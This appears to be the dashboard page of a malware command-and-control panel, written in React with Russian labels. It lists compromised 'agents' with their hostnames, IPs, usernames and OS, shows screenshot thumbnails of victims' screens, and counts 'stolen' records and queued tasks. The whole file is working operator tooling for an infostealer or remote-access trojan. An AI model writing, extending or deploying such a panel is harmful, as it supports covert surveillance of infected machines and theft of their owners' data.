import { useEffect, useMemo, useState } from "react";
import { useNavigate } from "react-router-dom";
import { get } from "../api/http";
import { useSocket } from "../api/ws";
import { Glass, StatusDot } from "../components/Glass";
import { useAgents, type Agent } from "../store/agents";

export default function Dashboard() {
  const { agents, order, setAll, patch, upsert } = useAgents();
  const [query, setQuery] = useState("");
  const [stats, setStats] = useState<Record<string, number>>({});
  const nav = useNavigate();

  useEffect(() => {
    get<Agent[]>("/agents").then(setAll).catch(() => {});
    const tick = () => get<Record<string, number>>("/stats").then(setStats).catch(() => {});
    tick();
    const id = setInterval(tick, 10000);
    return () => clearInterval(id);
  }, [setAll]);

  useSocket((e) => {
    const p = e.payload as Record<string, string>;
    if (e.type === "agent_online") patch(p.agent_id, { status: "online" });
    if (e.type === "agent_offline") patch(p.agent_id, { status: "offline" });
    if (e.type === "agent_registered") get<Agent>(`/agents/${p.agent_id}`).then(upsert).catch(() => {});
  });

  const list = useMemo(
    () =>
      order
        .map((id) => agents[id])
        .filter(Boolean)
        .filter((a) => !query || `${a.hostname} ${a.ip} ${a.username} ${a.os}`.toLowerCase().includes(query.toLowerCase()))
        .sort((a, b) => Number(b.pinned) - Number(a.pinned) || (a.status === "online" ? -1 : 1)),
    [order, agents, query],
  );

  return (
    <div className="space-y-5">
      <div className="grid grid-cols-2 gap-3 md:grid-cols-4">
        {[
          ["Онлайн", stats.agents_online ?? 0],
          ["Всего", stats.agents_total ?? 0],
          ["Записей", stats.stolen_records ?? 0],
          ["В очереди", stats.tasks_pending ?? 0],
        ].map(([label, value], i) => (
          <Glass key={String(label)} delay={i * 0.05} className="p-4">
            <p className="text-[11px] uppercase tracking-wider text-zinc-500">{label}</p>
            <p className="text-2xl font-semibold">{String(value)}</p>
          </Glass>
        ))}
      </div>

      <input className="field max-w-sm" placeholder="Поиск: хост, IP, юзер, ОС" value={query} onChange={(e) => setQuery(e.target.value)} />

      <div className="grid gap-4 sm:grid-cols-2 lg:grid-cols-3 xl:grid-cols-4">
        {list.map((a, i) => (
          <Glass
            key={a.id}
            delay={Math.min(i * 0.03, 0.3)}
            className="group cursor-pointer overflow-hidden p-0 transition-transform hover:-translate-y-0.5"
            onClick={() => nav(`/agent/${a.id}`)}
          >
            <div className="relative aspect-video overflow-hidden bg-black/50">
              {a.thumb ? (
                <img src={`data:image/jpeg;base64,${a.thumb}`} className="h-full w-full object-cover" alt="" />
              ) : (
                <div className="flex h-full items-center justify-center text-xs text-zinc-600">нет кадра</div>
              )}
              <span className="absolute left-2 top-2 flex items-center gap-1.5 rounded-full bg-black/60 px-2 py-0.5 text-[10px] backdrop-blur">
                <StatusDot status={a.status} />
                {a.status}
              </span>
            </div>
            <div className="space-y-1 p-3">
              <p className="truncate text-sm font-medium">{a.hostname || a.id.slice(0, 8)}</p>
              <p className="truncate text-[11px] text-zinc-500">{a.username} · {a.os} {a.os_version}</p>
              <p className="font-mono text-[11px] text-cyan/80">{a.ip}</p>
            </div>
          </Glass>
        ))}
        {list.length === 0 && <p className="col-span-full py-10 text-center text-sm text-zinc-500">Агентов нет</p>}
      </div>
    </div>
  );
}
